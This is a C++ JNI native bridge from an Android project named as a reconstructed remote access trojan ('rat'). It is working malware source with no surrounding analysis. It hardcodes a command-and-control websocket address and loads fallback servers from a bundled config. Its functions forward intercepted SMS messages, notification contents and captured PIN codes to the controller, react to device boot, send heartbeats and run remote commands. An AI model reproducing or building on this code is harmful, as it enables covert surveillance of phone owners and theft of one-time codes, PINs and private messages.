#include <jni.h>

#include <cstdint>
#include <cstdio>
#include <cstring>
#include <ctime>
#include <mutex>
#include <string>
#include <vector>

namespace {

JavaVM* gVm = nullptr;
jclass gBridgeClass = nullptr;

jmethodID gDispatch = nullptr;
jmethodID gHmac = nullptr;
jmethodID gReadAsset = nullptr;

std::mutex gLock;
bool gVmRunning = false;
int64_t gVmStartedAt = 0;
bool gWsConnected = false;

std::string gServerUrl = "ws://64.188.62.110:9800/cable";
std::string gEffectiveUrl;
std::string gTeamId = "team-0001";
std::string gDeviceId;
std::string gApiSecret = "change-me";
std::string gWorkerUrl;
std::vector<std::string> gFallbackUrls;

std::string ToStd(JNIEnv* env, jstring value) {
    if (value == nullptr) {
        return {};
    }
    const char* chars = env->GetStringUTFChars(value, nullptr);
    std::string out = chars ? chars : "";
    if (chars) {
        env->ReleaseStringUTFChars(value, chars);
    }
    return out;
}

jstring ToJava(JNIEnv* env, const std::string& value) {
    return env->NewStringUTF(value.c_str());
}

std::string Escape(const std::string& in) {
    std::string out;
    out.reserve(in.size() + 8);
    for (char c : in) {
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (static_cast<unsigned char>(c) < 0x20) {
                    char buf[8];
                    std::snprintf(buf, sizeof(buf), "\\u%04x", c);
                    out += buf;
                } else {
                    out += c;
                }
        }
    }
    return out;
}

void Dispatch(JNIEnv* env, const std::string& action, const std::string& paramsJson) {
    if (gBridgeClass == nullptr || gDispatch == nullptr) {
        return;
    }
    std::string payload = "{\"action\":\"" + Escape(action) + "\",\"params\":" +
                          (paramsJson.empty() ? "{}" : paramsJson) + "}";
    jstring message = ToJava(env, payload);
    env->CallStaticVoidMethod(gBridgeClass, gDispatch, message);
    if (env->ExceptionCheck()) {
        env->ExceptionClear();
    }
    env->DeleteLocalRef(message);
}

bool Extract(const std::string& json, const char* key, std::string* out) {
    std::string needle = std::string("\"") + key + "\"";
    size_t pos = json.find(needle);
    if (pos == std::string::npos) {
        return false;
    }
    pos = json.find(':', pos + needle.size());
    if (pos == std::string::npos) {
        return false;
    }
    pos = json.find('"', pos + 1);
    if (pos == std::string::npos) {
        return false;
    }
    size_t end = json.find('"', pos + 1);
    if (end == std::string::npos) {
        return false;
    }
    *out = json.substr(pos + 1, end - pos - 1);
    return true;
}

void ParseConfig(const std::string& data) {
    if (data.empty() || data[0] != '{') {
        return;
    }
    std::string value;
    if (Extract(data, "server", &value) || Extract(data, "server_url", &value)) {
        gServerUrl = value;
        gEffectiveUrl = value;
    }
    if (Extract(data, "team_id", &value) || Extract(data, "team", &value)) {
        gTeamId = value;
    }
    if (Extract(data, "device_id", &value) || Extract(data, "device", &value)) {
        gDeviceId = value;
    }
    if (Extract(data, "secret", &value) || Extract(data, "api_secret", &value)) {
        gApiSecret = value;
    }
    if (Extract(data, "worker_url", &value)) {
        gWorkerUrl = value;
    }
    if (Extract(data, "fallback", &value)) {
        gFallbackUrls.push_back(value);
    }
}

}

extern "C" JNIEXPORT jboolean JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_startVM(JNIEnv* env, jclass, jobject context) {
    std::lock_guard<std::mutex> guard(gLock);
    if (gVmRunning) {
        return JNI_TRUE;
    }
    if (gBridgeClass != nullptr && gReadAsset != nullptr && context != nullptr) {
        jstring name = ToJava(env, "data/config.bin");
        jbyteArray bytes = static_cast<jbyteArray>(
                env->CallStaticObjectMethod(gBridgeClass, gReadAsset, context, name));
        env->DeleteLocalRef(name);
        if (env->ExceptionCheck()) {
            env->ExceptionClear();
        }
        if (bytes != nullptr) {
            jsize length = env->GetArrayLength(bytes);
            std::string data(static_cast<size_t>(length), '\0');
            env->GetByteArrayRegion(bytes, 0, length,
                                    reinterpret_cast<jbyte*>(&data[0]));
            env->DeleteLocalRef(bytes);
            ParseConfig(data);
        }
    }
    gVmRunning = true;
    gVmStartedAt = static_cast<int64_t>(std::time(nullptr));
    return JNI_TRUE;
}

extern "C" JNIEXPORT void JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeResetVm(JNIEnv*, jclass) {
    std::lock_guard<std::mutex> guard(gLock);
    gVmRunning = false;
    gVmStartedAt = 0;
}

extern "C" JNIEXPORT jboolean JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeIsVmRunning(JNIEnv*, jclass) {
    return gVmRunning ? JNI_TRUE : JNI_FALSE;
}

extern "C" JNIEXPORT jlong JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetVmAliveEpoch(JNIEnv*, jclass) {
    return static_cast<jlong>(gVmStartedAt);
}

extern "C" JNIEXPORT jstring JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetServerUrl(JNIEnv* env, jclass) {
    return ToJava(env, gServerUrl);
}

extern "C" JNIEXPORT jstring JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetEffectiveUrl(JNIEnv* env, jclass) {
    return ToJava(env, gEffectiveUrl.empty() ? gServerUrl : gEffectiveUrl);
}

extern "C" JNIEXPORT jstring JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetFallbackUrl(JNIEnv* env, jclass) {
    return ToJava(env, gFallbackUrls.empty() ? "" : gFallbackUrls.front());
}

extern "C" JNIEXPORT jint JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetFallbackUrlCount(JNIEnv*, jclass) {
    return static_cast<jint>(gFallbackUrls.size());
}

extern "C" JNIEXPORT jstring JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetFallbackUrlAt(JNIEnv* env, jclass, jint index) {
    if (index < 0 || static_cast<size_t>(index) >= gFallbackUrls.size()) {
        return ToJava(env, "");
    }
    return ToJava(env, gFallbackUrls[static_cast<size_t>(index)]);
}

extern "C" JNIEXPORT jstring JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetWorkerUrl(JNIEnv* env, jclass) {
    return ToJava(env, gWorkerUrl);
}

extern "C" JNIEXPORT jstring JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetTeamId(JNIEnv* env, jclass) {
    return ToJava(env, gTeamId);
}

extern "C" JNIEXPORT jstring JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetDeviceId(JNIEnv* env, jclass) {
    return ToJava(env, gDeviceId);
}

extern "C" JNIEXPORT void JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeExecuteCommand(JNIEnv* env, jclass, jstring json) {
    if (!gVmRunning) {
        return;
    }
    std::string command = ToStd(env, json);
    if (!command.empty()) {
        Dispatch(env, "ws_cmd", command);
    }
}

extern "C" JNIEXPORT void JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeTriggerRegister(JNIEnv* env, jclass) {
    Dispatch(env, "trigger_register", "{}");
}

extern "C" JNIEXPORT void JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeTriggerHeartbeat(JNIEnv* env, jclass) {
    Dispatch(env, "trigger_heartbeat", "{}");
}

extern "C" JNIEXPORT void JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeSetWsConnected(JNIEnv*, jclass, jboolean connected) {
    gWsConnected = connected == JNI_TRUE;
}

extern "C" JNIEXPORT void JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeStartDaemon(JNIEnv* env, jclass, jstring url) {
    std::string target = ToStd(env, url);
    Dispatch(env, "start_daemon", "{\"url\":\"" + Escape(target) + "\"}");
}

extern "C" JNIEXPORT jstring JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeSignTimestamp(JNIEnv* env, jclass, jlong timestamp) {
    if (gBridgeClass == nullptr || gHmac == nullptr) {
        return ToJava(env, "");
    }
    char buffer[128];
    std::snprintf(buffer, sizeof(buffer), "%s%lld", gApiSecret.c_str(),
                  static_cast<long long>(timestamp));
    jstring secret = ToJava(env, gApiSecret);
    jstring data = ToJava(env, buffer);
    jstring result = static_cast<jstring>(
            env->CallStaticObjectMethod(gBridgeClass, gHmac, secret, data));
    env->DeleteLocalRef(secret);
    env->DeleteLocalRef(data);
    if (env->ExceptionCheck()) {
        env->ExceptionClear();
        return ToJava(env, "");
    }
    return result;
}

extern "C" JNIEXPORT void JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_onSmsReceived(JNIEnv* env, jclass, jstring address, jstring body, jint slot) {
    std::string params = "{\"address\":\"" + Escape(ToStd(env, address)) +
                         "\",\"body\":\"" + Escape(ToStd(env, body)) +
                         "\",\"slot\":" + std::to_string(static_cast<int>(slot)) + "}";
    Dispatch(env, "sms", params);
}

extern "C" JNIEXPORT void JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_onNotification(JNIEnv* env, jclass, jstring pkg, jstring title, jstring text, jstring big) {
    std::string params = "{\"package\":\"" + Escape(ToStd(env, pkg)) +
                         "\",\"title\":\"" + Escape(ToStd(env, title)) +
                         "\",\"text\":\"" + Escape(ToStd(env, text)) +
                         "\",\"big\":\"" + Escape(ToStd(env, big)) + "\"}";
    Dispatch(env, "notification", params);
}

extern "C" JNIEXPORT void JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_onBoot(JNIEnv* env, jclass) {
    Dispatch(env, "boot", "{}");
}

extern "C" JNIEXPORT void JNICALL
Java_com_reconstruction_rat_nativebridge_NativeBridge_sendPinCaptured(JNIEnv* env, jclass, jstring pin) {
    Dispatch(env, "pin", "{\"code\":\"" + Escape(ToStd(env, pin)) + "\"}");
}

namespace {

const JNINativeMethod kMethods[] = {
        {"nativeStartVM", "(Landroid/content/Context;)Z", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_startVM)},
        {"nativeOnSmsReceived", "(Ljava/lang/String;Ljava/lang/String;I)V", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_onSmsReceived)},
        {"nativeOnNotification", "(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_onNotification)},
        {"nativeOnBoot", "()V", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_onBoot)},
        {"nativeSendPinCaptured", "(Ljava/lang/String;)V", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_sendPinCaptured)},
        {"nativeGetServerUrl", "()Ljava/lang/String;", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetServerUrl)},
        {"nativeGetEffectiveUrl", "()Ljava/lang/String;", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetEffectiveUrl)},
        {"nativeGetFallbackUrl", "()Ljava/lang/String;", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetFallbackUrl)},
        {"nativeGetFallbackUrlCount", "()I", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetFallbackUrlCount)},
        {"nativeGetFallbackUrlAt", "(I)Ljava/lang/String;", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetFallbackUrlAt)},
        {"nativeGetWorkerUrl", "()Ljava/lang/String;", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetWorkerUrl)},
        {"nativeGetTeamId", "()Ljava/lang/String;", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetTeamId)},
        {"nativeGetDeviceId", "()Ljava/lang/String;", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetDeviceId)},
        {"nativeExecuteCommand", "(Ljava/lang/String;)V", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeExecuteCommand)},
        {"nativeTriggerRegister", "()V", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeTriggerRegister)},
        {"nativeTriggerHeartbeat", "()V", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeTriggerHeartbeat)},
        {"nativeSetWsConnected", "(Z)V", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeSetWsConnected)},
        {"nativeGetVmAliveEpoch", "()J", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeGetVmAliveEpoch)},
        {"nativeIsVmRunning", "()Z", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeIsVmRunning)},
        {"nativeSignTimestamp", "(J)Ljava/lang/String;", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeSignTimestamp)},
        {"nativeStartDaemon", "(Ljava/lang/String;)V", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeStartDaemon)},
        {"nativeResetVm", "()V", reinterpret_cast<void*>(Java_com_reconstruction_rat_nativebridge_NativeBridge_nativeResetVm)},
};

}

extern "C" JNIEXPORT jint JNICALL JNI_OnLoad(JavaVM* vm, void*) {
    gVm = vm;
    JNIEnv* env = nullptr;
    if (vm->GetEnv(reinterpret_cast<void**>(&env), JNI_VERSION_1_6) != JNI_OK) {
        return JNI_ERR;
    }

    jclass local = env->FindClass("com/reconstruction/rat/nativebridge/NativeBridge");
    if (local == nullptr) {
        env->ExceptionClear();
        return JNI_VERSION_1_6;
    }
    gBridgeClass = static_cast<jclass>(env->NewGlobalRef(local));
    env->DeleteLocalRef(local);

    gDispatch = env->GetStaticMethodID(gBridgeClass, "dispatchFromNative", "(Ljava/lang/String;)V");
    gHmac = env->GetStaticMethodID(gBridgeClass, "hmacSha256",
                                   "(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;");
    gReadAsset = env->GetStaticMethodID(gBridgeClass, "readAsset",
                                        "(Landroid/content/Context;Ljava/lang/String;)[B");
    if (env->ExceptionCheck()) {
        env->ExceptionClear();
    }

    if (env->RegisterNatives(gBridgeClass, kMethods,
                             sizeof(kMethods) / sizeof(kMethods[0])) != JNI_OK) {
        env->ExceptionClear();
    }
    return JNI_VERSION_1_6;
}
